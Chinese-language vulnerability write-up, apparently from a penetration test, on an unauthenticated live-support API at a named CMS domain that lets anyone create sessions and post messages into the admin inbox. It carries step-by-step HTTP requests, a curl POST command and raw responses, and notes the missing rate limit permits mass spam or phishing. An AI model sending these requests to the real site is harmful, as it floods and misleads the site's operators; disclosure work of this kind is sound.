# CMS 运营后台 live-support 公共 API 未授权匿名会话创建/消息写入（运营后台收件箱注入）

## 概述
- 入口：`https://cms.xin99vip.com/api/live-support/thread`（运营后台 admin SPA 同域下的客服公共 API）
- 效果：任意人仅凭**自生成的 `X-Visitor-Id` UUID** 即可：
  - `GET` 读取该 UUID 对应会话；
  - `POST` 创建新会话并写入消息（201），消息进入 CMS 管理端「在线客服」收件箱（`admin_unread` 递增）。
  - 无需 token/登录；实测无限流（8 连发全 201）。
- 边界（已证否项）：
  - **无跨访客读取**：服务端按 UUID 严格隔离，换另一 UUID 读不到已写会话（对照阴性）；UUIDv4 不可枚举，IDOR 不成立。
  - 消息在后台用**文本插值渲染**，无存储型 XSS，影响限于匿名灌水/社工钓鱼内容注入运营后台。

## 前置条件
1. 可直连目标 cms 域名（本轮经本地代理出口实测）。
2. 无需任何账号/token；仅需在请求头自带一个 UUIDv4 作为 `X-Visitor-Id`——服务端不校验来源，**UUID 即会话身份**。

## 复现步骤

### 第 1 步：探路由（无身份基线，排除 404/401）
```
GET /api/live-support/thread HTTP/1.1
Host: cms.xin99vip.com
User-Agent: Mozilla/5.0 ... Chrome/130
```
→ `HTTP/1.1 400` `{"error":"invalid_visitor"}`
判据：接口可达但要求 visitor 身份 → 确认是**公共路由**而非 404/401。

### 第 2 步：自生成 UUID 读取（未授权读成立）
```
GET /api/live-support/thread HTTP/1.1
Host: cms.xin99vip.com
X-Visitor-Id: 6f1c2a8e-9b3d-4c5e-8a71-2d4f6b8c0e13
```
→ `HTTP/1.1 200` `{"messages":[]}`
判据：任意自生成 UUID 被接受为访客身份，无登录/token。

### 第 3 步：未授权写入（服务端自动建会话并持久化）
```bash
curl -s -X POST https://cms.xin99vip.com/api/live-support/thread \
  -H 'X-Visitor-Id: <你的UUIDv4>' \
  -H 'Content-Type: application/json' \
  -d '{"content":"hello-probe-1507"}'
```
→ `HTTP/1.1 201`
```json
{"id":2,"conversation_id":2,"sender_role":"user","sender_id":0,"content":"hello-probe-1507","created_at":"2026-11-03T12:14:28.484Z"}
```
判据：`conversation_id` 自动分配（此处 id=2）、`sender_role":"user"`、消息带 `created_at` 持久化 → 写入成立。

### 第 4 步：读回 + 证明进入运营后台收件箱
```
GET /api/live-support/thread HTTP/1.1
Host: cms.xin99vip.com
X-Visitor-Id: 6f1c2a8e-9b3d-4c5e-8a71-2d4f6b8c0e13
```
→ `HTTP/1.1 200`
```json
{"conversation":{"id":2,"visitor_id":"6f1c2a8e-...","portal_username":"","user_unread":0,"admin_unread":3,...},"messages":[{"id":2,...,"content":"hello-probe-1507"}]}
```
判据：写回内容可读，且 `admin_unread` 递增 → 消息已进入 CMS 管理端「在线客服」收件箱。

### 第 5 步：阴性对照（跨访客 IDOR 证否）
```
GET /api/live-support/thread HTTP/1.1
Host: cms.xin99vip.com
X-Visitor-Id: 11111111-1111-4111-8111-111111111111
```
→ `HTTP/1.1 200` `{"messages":[]}`
判据：换另一 UUID 读不到上述会话 → 会话按 UUID 隔离，UUID 不可枚举，跨访客 IDOR 不成立。

## 附加验证
- **无限流**：同参数连续 8 次 POST 全部 201 → 可批量灌水/钓鱼内容注入。
- **长度上限**：20000 字符 → `400 {"error":"content_too_long"}`。

## 失败时的常见原因
| 现象 | 原因 |
| --- | --- |
| `400 {"error":"invalid_visitor"}` | 未带 `X-Visitor-Id` 头，或值不是合法 UUID 格式 |
| `400 {"error":"content_too_long"}` | 消息体超过长度上限（实测 20000 字符即超） |
| 404 / 连接失败 | 目标下线或路由变更；先重打第 1 步基线确认 `/api/live-support/thread` 是否仍返回 400 invalid_visitor |
| 返回 200 但 messages 为空 | 正常——新 UUID 的会话就是空的；先 POST 再 GET 才有内容 |

## 时间线
2026-11-03 20:12–20:17 实测（本机 curl 经自建代理出口），以上响应均为目标原始回显。